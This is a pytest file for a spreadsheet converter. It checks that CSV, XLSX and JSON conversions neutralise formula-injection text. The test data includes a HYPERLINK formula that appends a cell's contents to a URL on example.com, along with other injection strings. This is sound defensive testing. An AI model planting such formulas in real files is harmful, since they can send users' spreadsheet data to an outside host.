# SPDX-License-Identifier: AGPL-3.0-or-later
"""Text that a spreadsheet program would run as a formula stays text.

A CSV written from an XLSX or a JSON file puts an apostrophe in front of text
starting with = + - @, a tab or a carriage return; numbers stay as they are.
CSV → XLSX keeps text starting with "=" as text instead of writing a formula.
"""

from __future__ import annotations

import csv
import json

import openpyxl
import pytest

from app.converters.spreadsheet import (
    CsvToXlsxConverter,
    JsonToCsvConverter,
    XlsxToCsvConverter,
)

_FORMULA_TEXT = ["=1+1", "+1", "-1+1", "@SUM(A1)", '=HYPERLINK("http://example.com/?d="&A1)']


def _csv_rows(path) -> list[list[str]]:
    with path.open(encoding="utf-8", newline="") as f:
        return list(csv.reader(f))


def test_xlsx_to_csv_puts_an_apostrophe_before_formula_text(tmp_path):
    src, out = tmp_path / "in.xlsx", tmp_path / "out.csv"
    wb = openpyxl.Workbook()
    ws = wb.active
    for text in _FORMULA_TEXT:
        ws.append([text, "plain", -5, 2.5])
    for row in ws.iter_rows():
        row[0].data_type = "s"  # text cells, as a sheet holds such text
    wb.save(src)

    XlsxToCsvConverter().run(src, out)

    rows = _csv_rows(out)
    assert [row[0] for row in rows] == [f"'{text}" for text in _FORMULA_TEXT]
    assert all(row[1:] == ["plain", "-5", "2.5"] for row in rows)


def test_json_to_csv_puts_an_apostrophe_before_formula_text_in_names_and_values(tmp_path):
    src, out = tmp_path / "in.json", tmp_path / "out.csv"
    values = [*_FORMULA_TEXT, "\t=1+1", "\r=1+1"]
    src.write_text(json.dumps([{"=name": v, "n": -5} for v in values]), encoding="utf-8")

    JsonToCsvConverter().run(src, out)

    rows = _csv_rows(out)
    assert rows[0] == ["'=name", "n"]
    assert rows[1:] == [[f"'{v}", "-5"] for v in values]


def test_csv_to_xlsx_keeps_formula_text_as_text(tmp_path):
    src, out = tmp_path / "in.csv", tmp_path / "out.xlsx"
    with src.open("w", encoding="utf-8", newline="") as f:
        csv.writer(f).writerow([*_FORMULA_TEXT, "plain"])

    CsvToXlsxConverter().run(src, out)

    cells = next(openpyxl.load_workbook(out).active.iter_rows())
    assert [(c.value, c.data_type) for c in cells] == [(v, "s") for v in [*_FORMULA_TEXT, "plain"]]


@pytest.mark.parametrize("cap", [None, 1_000_000])
def test_xlsx_to_csv_puts_the_apostrophe_with_and_without_an_output_cap(tmp_path, cap):
    """With an output cap the rows go through a writer of their own."""
    src, out = tmp_path / "in.xlsx", tmp_path / "out.csv"
    wb = openpyxl.Workbook()
    wb.active.append(["-1+1", -5])
    wb.save(src)

    XlsxToCsvConverter().run(src, out, **({} if cap is None else {"max_output_bytes": cap}))

    assert _csv_rows(out) == [["'-1+1", "-5"]]
